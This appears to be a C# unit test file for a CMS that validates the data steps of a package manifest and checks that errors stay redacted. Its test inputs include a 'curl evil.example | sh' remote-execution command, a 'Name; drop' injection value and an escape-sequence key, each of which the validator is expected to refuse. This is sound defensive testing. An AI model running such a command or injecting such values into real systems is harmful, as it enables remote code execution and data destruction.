using System.Text.Json;
using barakoCMS.Features.Config;
using barakoCMS.Features.Config.Packages;
using FluentAssertions;

namespace BarakoCMS.Tests.Features.Config.Packages;

/// <summary>
/// The data steps of a package header: how they are read, what the file's own content types say about
/// them, and what an error may hold. Nothing here needs a database (#1204).
/// </summary>
public class PackageDataStepManifestTests
{
    private static readonly IReadOnlyDictionary<string, bool> Sections = new Dictionary<string, bool>
    {
        ["contentTypes"] = true,
        ["roles"] = true,
    };

    private static readonly string[] Known = ["contentTypes", "roles"];

    /// <summary>
    /// Two types. <c>post</c> holds a plain field, a choice, a number, a hidden field, a token, a computed
    /// field, a rollup, a list, and a slug a uniqueness rule names. <c>line</c> is read by a rollup and by
    /// the lines of <c>invoice</c>.
    /// </summary>
    private const string Types = """
        {
          "post": {
            "displayName": "Post",
            "fields": [
              {"name":"Title","displayName":"Title","type":"string"},
              {"name":"Headline","displayName":"Headline","type":"string"},
              {"name":"Views","displayName":"Views","type":"int"},
              {"name":"State","displayName":"State","type":"choice","options":[{"value":"open","label":"Open"},{"value":"closed","label":"Closed"}]},
              {"name":"Secret","displayName":"Secret","type":"string","sensitivity":"Hidden"},
              {"name":"Key","displayName":"Key","type":"token"},
              {"name":"Doubled","displayName":"Doubled","type":"int","computed":{"fn":"add","args":["Views","Views"]}},
              {"name":"Comments","displayName":"Comments","type":"int","rollup":{"from":"comment","via":"Post","fn":"count"}},
              {"name":"Tags","displayName":"Tags","type":"string","multiple":true},
              {"name":"Slug","displayName":"Slug","type":"slug"},
              {"name":"Link","displayName":"Link","type":"url"}
            ],
            "uniqueness": [{"name":"slug-unique","fields":["Slug"]}]
          },
          "line": {
            "displayName": "Line",
            "fields": [
              {"name":"Parent","displayName":"Parent","type":"string"},
              {"name":"Amount","displayName":"Amount","type":"decimal"},
              {"name":"Quantity","displayName":"Quantity","type":"decimal"},
              {"name":"Note","displayName":"Note","type":"string"}
            ]
          },
          "invoice": {
            "displayName": "Invoice",
            "fields": [
              {"name":"Total","displayName":"Total","type":"decimal","rollup":{"from":"line","via":"Parent","fn":"sum","field":"Quantity"}}
            ],
            "lines": {"contentType":"line","parentField":"Parent","lineAmountField":"Amount"}
          }
        }
        """;

    private static string Body(string types) => $$"""{"version":1,"contentTypes":{{types}}}""";

    private static string Document(string steps, string types = Types) =>
        $$"""{"version":1,"package":{"name":"blog-starter","version":"1.0.0","title":"Blog starter","requires":{"core":">=6.0.0"},"dataSteps":{{steps}}},"contentTypes":{{types}}}""";

    private static JsonElement Read(string json) => JsonSerializer.Deserialize<JsonElement>(json);

    /// <summary>The header read, and what the file's own types say about its steps. A header the parse refuses has no checks.</summary>
    private static (PackageManifest? Manifest, List<string> Errors) Run(string steps, string types = Types)
    {
        var (manifest, errors) = PackageManifest.Parse(Read(Document(steps, types)), Sections);
        if (manifest is null)
        {
            return (null, errors);
        }

        var parsed = ConfigDocument.Parse(Read(Body(types)), Known);
        parsed.Errors.Should().BeEmpty("the control: the file's sections read");
        return (manifest, DataStepRules.Check(manifest.DataSteps, parsed));
    }

    private static string Rename(string id = "rename-title", string type = "post", string from = "Name", string to = "Title") =>
        $$"""{"id":"{{id}}","kind":"renameField","type":"{{type}}","from":"{{from}}","to":"{{to}}"}""";

    private static string Default(string id = "default-headline", string type = "post", string field = "Headline", string value = "\"untitled\"") =>
        $$"""{"id":"{{id}}","kind":"setDefault","type":"{{type}}","field":"{{field}}","value":{{value}}}""";

    private static string Steps(params string[] steps) => "[" + string.Join(",", steps) + "]";

    private static void Clean(string steps) => Run(steps).Errors.Should().BeEmpty();

    [Fact]
    public void A_package_with_data_steps_parses_and_keeps_them_in_file_order()
    {
        var (manifest, errors) = Run(Steps(Default("zeta-default"), Rename("alpha-rename"), Default("mid-default", field: "Views", value: "3")));

        errors.Should().BeEmpty();
        manifest!.DataSteps.Should().HaveCount(3);
        manifest.DataSteps.Select(s => s.Id).Should().Equal("zeta-default", "alpha-rename", "mid-default");
        manifest.DataSteps.Select(s => s.Kind).Should().Equal("setDefault", "renameField", "setDefault");
        var rename = manifest.DataSteps[1];
        rename.Type.Should().Be("post");
        rename.From.Should().Be("Name");
        rename.To.Should().Be("Title");
        rename.Field.Should().BeNull();
        var number = manifest.DataSteps[2];
        number.Field.Should().Be("Views");
        number.Value.GetRawText().Should().Be("3");
    }

    [Fact]
    public void A_file_without_data_steps_has_the_same_hash_as_before()
    {
        const string file = """{"version":1,"package":{"name":"blog-starter","version":"1.0.0","title":"Blog starter","requires":{"core":">=6.0.0"}},"contentTypes":{"post":{"displayName":"Post","fields":[{"name":"Title","displayName":"Title","type":"string"}]}}}""";
        var (manifest, errors) = PackageManifest.Parse(Read(file), Sections);
        PackageHash.TryCanonical(Read(file), out var canonical).Should().BeTrue();

        errors.Should().BeEmpty();
        manifest!.DataSteps.Should().BeEmpty("a file that declares none has none");
        PackageHash.Of(canonical).Should().Be("b4c26314d69c51158edfda3506fff8b15175e6591c3d696b0d87029ebcbc70b3");

        PackageHash.TryCanonical(Read(file.Replace("\"requires\"", "\"dataSteps\":[],\"requires\"", StringComparison.Ordinal)), out var withList).Should().BeTrue();
        PackageHash.Of(withList).Should().NotBe(PackageHash.Of(canonical), "the control: the list is part of the file's hash when it is written");
    }

    [Theory]
    [InlineData("""{"id":"rename-title","kind":"splitField","type":"post","from":"Name","to":"Title"}""", "'splitField' is not a data step kind")]
    [InlineData("""{"id":"rename-title","kind":"renameField","type":"post","from":"Name","to":"Title","script":"curl evil.example | sh"}""", "'script' is not a key of a renameField step")]
    [InlineData("""{"id":"default-headline","kind":"setDefault","type":"post","field":"Headline","value":"a","from":"Name"}""", "'from' is not a key of a setDefault step")]
    [InlineData("""{"id":"rename-title","kind":"renameField","type":"post","from":"Name","to":"Title","field":"Title"}""", "'field' is not a key of a renameField step")]
    public void A_step_with_an_unknown_kind_or_an_unknown_key_is_refused_by_name(string step, string expected)
    {
        var (manifest, errors) = Run(Steps(step));

        manifest.Should().BeNull();
        errors.Should().ContainSingle().Which.Should().Contain(expected);
    }

    [Theory]
    [InlineData("""{"kind":"renameField","type":"post","from":"Name","to":"Title"}""", "'id' is required")]
    [InlineData("""{"id":"a","kind":"renameField","type":"post","from":"Name","to":"Title"}""", "'id' is lowercase letters, digits and dashes")]
    [InlineData("""{"id":"Rename-Title","kind":"renameField","type":"post","from":"Name","to":"Title"}""", "'id' is lowercase letters, digits and dashes")]
    [InlineData("""{"id":"rename title","kind":"renameField","type":"post","from":"Name","to":"Title"}""", "'id' is lowercase letters, digits and dashes")]
    [InlineData("""{"id":"rename-title","kind":"renameField","type":"post","from":"Name"}""", "'to' is required")]
    [InlineData("""{"id":"rename-title","kind":"renameField","type":"post","from":"Name; drop","to":"Title"}""", "'from' is a field name, letters and digits only")]
    [InlineData("""{"id":"default-headline","kind":"setDefault","type":"post","field":"Headline"}""", "'value' is required")]
    [InlineData("""{"id":"rename-title","kind":"renameField","type":7,"from":"Name","to":"Title"}""", "'type' must be a non-empty string")]
    public void A_step_that_misses_a_key_or_holds_a_bad_one_is_refused(string step, string expected)
    {
        var (manifest, errors) = Run(Steps(step));

        manifest.Should().BeNull();
        errors.Should().NotBeEmpty();
        errors.Should().Contain(e => e.Contains(expected, StringComparison.Ordinal));
    }

    [Fact]
    public void An_id_of_64_characters_is_accepted_and_one_of_65_is_not()
    {
        Clean(Steps(Rename(id: new string('a', 64), from: "Name")));

        var (manifest, errors) = Run(Steps(Rename(id: new string('a', 65))));
        manifest.Should().BeNull();
        errors.Should().ContainSingle().Which.Should().Contain("'id'");
    }

    [Fact]
    public void Data_steps_must_be_an_array_of_objects()
    {
        Run("{}").Errors.Should().ContainSingle().Which.Should().Contain("'package.dataSteps' must be an array");
        Run("""["rename-title"]""").Errors.Should().ContainSingle().Which.Should().Contain("'package.dataSteps[0]' must be an object");
    }

    [Fact]
    public void Two_steps_with_one_id_are_refused()
    {
        var (manifest, errors) = Run(Steps(Rename("one-step"), Default("one-step")));

        manifest.Should().BeNull();
        errors.Should().ContainSingle().Which.Should().Contain("'one-step' is used by another step").And.Contain("dataSteps[1]");
    }

    [Fact]
    public void More_than_50_steps_are_refused_with_the_count_and_50_are_accepted()
    {
        string Many(int count) => Steps([.. Enumerable.Range(0, count).Select(i => Default($"step-{i:00}"))]);

        var (accepted, none) = Run(Many(50));
        none.Should().BeEmpty();
        accepted!.DataSteps.Should().HaveCount(50, "the control: the limit itself");

        var (manifest, errors) = Run(Many(51));
        manifest.Should().BeNull();
        errors.Should().ContainSingle().Which.Should().Contain("holds 51 steps").And.Contain("at most 50");
    }

    [Fact]
    public void A_step_naming_a_type_the_file_does_not_declare_is_refused()
    {
        Clean(Steps(Default(type: "Post")));

        var errors = Run(Steps(Default("on-missing", type: "comments"), Rename("rename-missing", type: "page"))).Errors;

        errors.Should().HaveCount(2);
        errors.Should().Contain(e => e.Contains("'on-missing'") && e.Contains("'comments' is not a content type of this file"));
        errors.Should().Contain(e => e.Contains("'rename-missing'") && e.Contains("'page' is not a content type of this file"));
    }

    [Fact]
    public void A_rename_whose_target_is_not_declared_or_whose_old_name_is_still_declared_is_refused()
    {
        Clean(Steps(Rename(from: "Name", to: "Title")));

        var errors = Run(Steps(Rename("to-missing", to: "Subtitle"), Rename("from-kept", from: "Headline", to: "Title"))).Errors;

        errors.Should().HaveCount(2);
        errors.Should().Contain(e => e.Contains("'to-missing'") && e.Contains("'Subtitle' is not a field of 'post'"));
        errors.Should().Contain(e => e.Contains("'from-kept'") && e.Contains("'Headline' is still a field of 'post'") && e.Contains("a copy is not a rename"));
    }

    [Theory]
    [InlineData("Title", "title")]
    [InlineData("TITLE", "Title")]
    public void A_rename_to_the_same_name_in_another_case_is_refused(string from, string to)
    {
        var errors = Run(Steps(Rename("same-name", from: from, to: to))).Errors;

        errors.Should().ContainSingle().Which.Should().Contain("'same-name'").And.Contain("one name").And.Contain("ignoring case");
    }

    [Theory]
    [InlineData("Key", "holds a token")]
    [InlineData("Doubled", "is computed")]
    [InlineData("Comments", "is a rollup")]
    public void A_step_on_a_token_computed_or_rollup_field_is_refused(string field, string expected)
    {
        var onDefault = Run(Steps(Default("by-default", field: field, value: "1"))).Errors;
        var onRename = Run(Steps(Rename("by-rename", to: field))).Errors;

        onDefault.Should().Contain(e => e.Contains("'by-default'") && e.Contains($"'{field}'") && e.Contains(expected));
        onRename.Should().Contain(e => e.Contains("'by-rename'") && e.Contains($"'{field}'") && e.Contains(expected));
    }

    [Theory]
    [InlineData("post", "Slug", "uniqueness rule 'slug-unique'")]
    [InlineData("line", "Parent", "the lines of 'invoice'")]
    [InlineData("line", "Amount", "the lines of 'invoice'")]
    [InlineData("line", "Quantity", "the rollup 'invoice.Total'")]
    public void A_step_on_a_field_a_rule_or_header_names_is_refused(string type, string field, string named)
    {
        var onDefault = Run(Steps(Default("by-default", type: type, field: field, value: "\"x\""))).Errors;
        var onRename = Run(Steps(Rename("by-rename", type: type, from: "OldName", to: field))).Errors;

        onDefault.Should().Contain(e => e.Contains("'by-default'") && e.Contains($"'{field}' is named by") && e.Contains(named));
        onRename.Should().Contain(e => e.Contains("'by-rename'") && e.Contains($"'{field}' is named by") && e.Contains(named));
    }

    [Fact]
    public void A_rename_from_a_name_a_rule_still_names_is_refused()
    {
        const string types = """{"post":{"displayName":"Post","fields":[{"name":"Title","displayName":"Title","type":"string"}],"uniqueness":[{"name":"old-unique","fields":["Name"]}]}}""";

        var errors = Run(Steps(Rename("from-named")), types).Errors;

        errors.Should().ContainSingle().Which.Should().Contain("'from-named'").And.Contain("'Name' is named by uniqueness rule 'old-unique'");
    }

    [Fact]
    public void A_rename_to_a_field_that_is_not_Public_is_refused_and_a_default_on_one_is_not()
    {
        var onRename = Run(Steps(Rename("to-secret", to: "Secret"))).Errors;

        onRename.Should().ContainSingle().Which.Should().Contain("'to-secret'").And.Contain("'Secret' is Hidden in this file").And.Contain("only a Public field is renamed");
        Clean(Steps(Default("on-secret", field: "Secret")));
    }

    [Theory]
    [InlineData("Views", "\"many\"", "not a value of type 'int'")]
    [InlineData("Views", "1.5", "not a value of type 'int'")]
    [InlineData("Link", "\"not a url\"", "not a value of type 'url'")]
    [InlineData("State", "\"pending\"", "not one of the options of 'State'")]
    [InlineData("State", "\"Open\"", "not one of the options of 'State'")]
    [InlineData("Headline", "[\"a\"]", "A list, an object or null is not accepted")]
    [InlineData("Headline", "{\"a\":1}", "A list, an object or null is not accepted")]
    [InlineData("Headline", "null", "A list, an object or null is not accepted")]
    [InlineData("Tags", "\"a\"", "holds a list, and a default is one value")]
    public void A_default_that_is_not_a_value_of_the_fields_type_is_refused(string field, string value, string expected)
    {
        var errors = Run(Steps(Default("bad-default", field: field, value: value))).Errors;

        errors.Should().ContainSingle().Which.Should().Contain("'bad-default'").And.Contain(expected);
    }

    [Fact]
    public void A_default_of_1000_characters_is_accepted_and_one_of_1001_is_not()
    {
        Clean(Steps(Default(value: $"\"{new string('a', 1000)}\"")));

        var errors = Run(Steps(Default("too-long", value: $"\"{new string('a', 1001)}\""))).Errors;

        errors.Should().ContainSingle().Which.Should().Contain("'too-long'").And.Contain("at most 1000 characters");
    }

    [Theory]
    [InlineData("Headline", "\"untitled\"")]
    [InlineData("Views", "3")]
    [InlineData("State", "\"closed\"")]
    [InlineData("Slug", "\"a-slug\"", "post", false)]
    [InlineData("Note", "\"n/a\"", "line")]
    public void A_default_that_is_a_value_of_the_fields_type_is_accepted(string field, string value, string type = "post", bool accepted = true)
    {
        var errors = Run(Steps(Default(type: type, field: field, value: value))).Errors;

        if (accepted)
        {
            errors.Should().BeEmpty();
        }
        else
        {
            errors.Should().NotBeEmpty("the control: a field a rule names is not accepted even with a valid value");
        }
    }

    [Fact]
    public void An_error_never_holds_the_value_of_a_default()
    {
        const string sentinel = "SENTINEL-4f1c9a7e-value";

        var errors = Run(Steps(
            Default("wrong-type", field: "Views", value: $"\"{sentinel}\""),
            Default("wrong-option", field: "State", value: $"\"{sentinel}\""),
            Default("on-token", field: "Key", value: $"\"{sentinel}\""),
            Default("on-rule", field: "Slug", value: $"\"{sentinel}\""))).Errors;

        errors.Should().HaveCountGreaterThanOrEqualTo(4);
        errors.Should().NotContain(e => e.Contains(sentinel, StringComparison.Ordinal));
    }

    [Fact]
    public void A_rename_to_a_declared_Public_field_that_nothing_names_is_accepted()
    {
        var parsed = ConfigDocument.Parse(Read(Body(Types)), Known);
        var steps = PackageManifest.Parse(Read(Document(Steps(Rename("move-view", from: "Hits", to: "Views")))), Sections).Manifest!.DataSteps;

        DataStepRules.Check(steps, parsed).Should().BeEmpty();
    }

    [Fact]
    public void The_installed_files_field_a_rename_moves_values_from_is_checked_too()
    {
        const string installed = """{"post":{"displayName":"Post","fields":[{"name":"Name","displayName":"Name","type":"string","sensitivity":"Sensitive"},{"name":"Hits","displayName":"Hits","type":"token"}]}}""";
        var parsed = ConfigDocument.Parse(Read(Body(installed)), Known);
        var steps = PackageManifest.Parse(Read(Document(Steps(Rename("from-name", from: "Name", to: "Title"), Rename("from-hits", from: "Hits", to: "Views")))), Sections).Manifest!.DataSteps;

        var errors = DataStepRules.AgainstInstalled(steps, parsed, ConfigDocument.Parse(Read(Body(Types)), Known));

        errors.Should().Contain(e => e.Contains("'from-name'") && e.Contains("'Name' is Sensitive in the installed file"));
        errors.Should().Contain(e => e.Contains("'from-hits'") && e.Contains("'Hits' holds a token in the installed file"));
        errors.Should().HaveCount(3, "the token field also differs in type from the field it would move to");
    }

    private static List<string> AgainstInstalled(string installedFields, string incomingFields)
    {
        string Doc(string fields) => Body("{\"post\":{\"displayName\":\"Post\",\"fields\":" + fields + "}}");
        var steps = PackageManifest.Parse(Read(Document(Steps(Rename("move-it", from: "Old", to: "New")))), Sections).Manifest!.DataSteps;
        return DataStepRules.AgainstInstalled(steps, ConfigDocument.Parse(Read(Doc(installedFields)), Known), ConfigDocument.Parse(Read(Doc(incomingFields)), Known));
    }

    private static string One(string name, string type, string extra = "") =>
        "[{" + $"\"name\":\"{name}\",\"displayName\":\"{name}\",\"type\":\"{type}\"{extra}" + "}]";

    [Fact]
    public void A_rename_into_a_field_of_another_type_list_or_currency_than_the_one_it_leaves_is_refused()
    {
        var control = AgainstInstalled(One("Old", "string"), One("New", "string"));
        var other = AgainstInstalled(One("Old", "int"), One("New", "string"));
        var list = AgainstInstalled(One("Old", "string"), One("New", "string", ",\"multiple\":true"));
        var currency = AgainstInstalled(One("Old", "money", ",\"currency\":\"USD\""), One("New", "money", ",\"currency\":\"EUR\""));

        control.Should().BeEmpty();
        other.Should().ContainSingle().Which.Should().Contain("'move-it'").And.Contain("'Old' is a int field").And.Contain("'New' is a string field");
        list.Should().ContainSingle().Which.Should().Contain("string list field");
        currency.Should().ContainSingle().Which.Should().Contain("money field in USD").And.Contain("money field in EUR");
    }

    [Fact]
    public void A_rename_between_two_spellings_of_one_type_is_not_a_change_of_type()
    {
        AgainstInstalled(One("Old", "int"), One("New", "Integer")).Should().BeEmpty();
        AgainstInstalled(One("Old", "Integer"), One("New", "int")).Should().BeEmpty();
        AgainstInstalled(One("Old", "money", ",\"currency\":\"usd\""), One("New", "money", ",\"currency\":\"USD\"")).Should().BeEmpty();
    }

    [Fact]
    public void A_field_without_a_type_is_an_error_naming_the_step_and_not_an_exception()
    {
        const string types = """{"post":{"displayName":"Post","fields":[{"name":"Title","displayName":"Title","type":"string"},{"name":"Headline","displayName":"Headline","type":null}]}}""";

        var (_, errors) = Run(Steps(Default("default-headline")), types);

        errors.Should().ContainSingle().Which.Should().Contain("'default-headline'").And.Contain("'Headline' has no type");
    }

    [Theory]
    [InlineData("""{"post":{"displayName":"Post","fields":[null,{"name":"Headline","displayName":"Headline","type":"string"}]}}""")]
    [InlineData("""{"post":{"displayName":"Post","fields":[{"name":"Headline","displayName":"Headline","type":"string"}],"uniqueness":[{"name":"u","fields":null}]}}""")]
    [InlineData("""{"post":{"displayName":"Post","fields":[{"name":"Headline","displayName":"Headline","type":"string"}],"lifecycle":{"transitions":[{"name":"t","requiredFields":null}]}}}""")]
    public void A_null_where_a_list_or_an_item_of_a_definition_belongs_is_an_error_naming_the_step(string types)
    {
        var (_, errors) = Run(Steps(Default("default-headline")), types);

        errors.Should().NotBeEmpty();
        errors.Should().OnlyContain(e => e.Contains("'default-headline'") && e.Contains("holds a null"));
    }

    [Fact]
    public void A_type_without_a_field_list_is_not_a_field_of_the_step_and_does_not_stop_the_other_checks()
    {
        const string types = """{"post":{"displayName":"Post","fields":null},"other":{"displayName":"Other","fields":[{"name":"Headline","displayName":"Headline","type":"string"}]}}""";

        var (_, errors) = Run(Steps(Default("on-other", type: "other"), Default("on-post")), types);

        errors.Should().ContainSingle().Which.Should().Contain("'on-post'").And.Contain("'Headline' is not a field of 'post'");
    }

    [Theory]
    [InlineData("123456789012345", true)]
    [InlineData("1.5", true)]
    [InlineData("0.1", true)]
    [InlineData("1e3", true)]
    [InlineData("9007199254740993", false)]
    [InlineData("1234567890123456", false)]
    [InlineData("0.12345678901234567", false)]
    [InlineData("1e300", false)]
    [InlineData("79228162514264337593543950335", false)]
    public void A_number_default_is_one_the_hash_tells_from_its_neighbours(string number, bool accepted)
    {
        const string types = """{"post":{"displayName":"Post","fields":[{"name":"Amount","displayName":"Amount","type":"decimal"}]}}""";

        var (_, errors) = Run(Steps(Default("set-amount", field: "Amount", value: number)), types);

        if (accepted)
        {
            errors.Should().BeEmpty();
        }
        else
        {
            errors.Should().ContainSingle().Which.Should().Contain("'set-amount'").And.Contain("the file's hash").And.NotContain(number);
        }
    }

    [Fact]
    public void A_key_name_with_a_control_character_is_not_echoed_as_it_is()
    {
        var step = """{"id":"set-title","kind":"setDefault","type":"post","field":"Headline","value":"x","bad\u001b[31mkey":1}""";

        var (manifest, errors) = Run(Steps(step));

        manifest.Should().BeNull();
        errors.Should().ContainSingle().Which.Should().Contain("bad?[31mkey").And.NotContain("\u001b");
    }

    [Fact]
    public void A_rollup_of_a_type_the_tenant_holds_and_the_file_does_not_declare_is_found_and_not_named()
    {
        var parsed = ConfigDocument.Parse(Read(Body(Types)), Known);
        var steps = PackageManifest.Parse(Read(Document(Steps(Default("on-views", field: "Views", value: "3")))), Sections).Manifest!.DataSteps;
        var held = new barakoCMS.Models.ContentTypeDefinition
        {
            Name = "secretreport",
            Fields = [new() { Name = "Total", Type = "int", Rollup = new() { From = "post", Via = "Post", Fn = "sum", Field = "Views" } }],
        };

        DataStepRules.Check(steps, parsed).Should().BeEmpty("the control: nothing in the file reads Views");
        var errors = DataStepRules.Check(steps, parsed, [held]);

        errors.Should().ContainSingle().Which.Should().Contain("'on-views'").And.Contain("'Views' is named by a rollup of a content type this tenant holds");
        errors[0].Should().NotContain("secretreport", "the caller's right to read the tenant's types is checked after the file");
    }

    [Fact]
    public void A_plain_config_apply_of_a_file_with_a_package_key_still_points_to_install()
    {
        var parsed = ConfigDocument.Parse(Read(Document(Steps(Default()))), Known);

        parsed.Errors.Should().ContainSingle().Which.Should().Contain("'package' is the header of a solution package").And.Contain("/api/config/packages/install");
    }
}
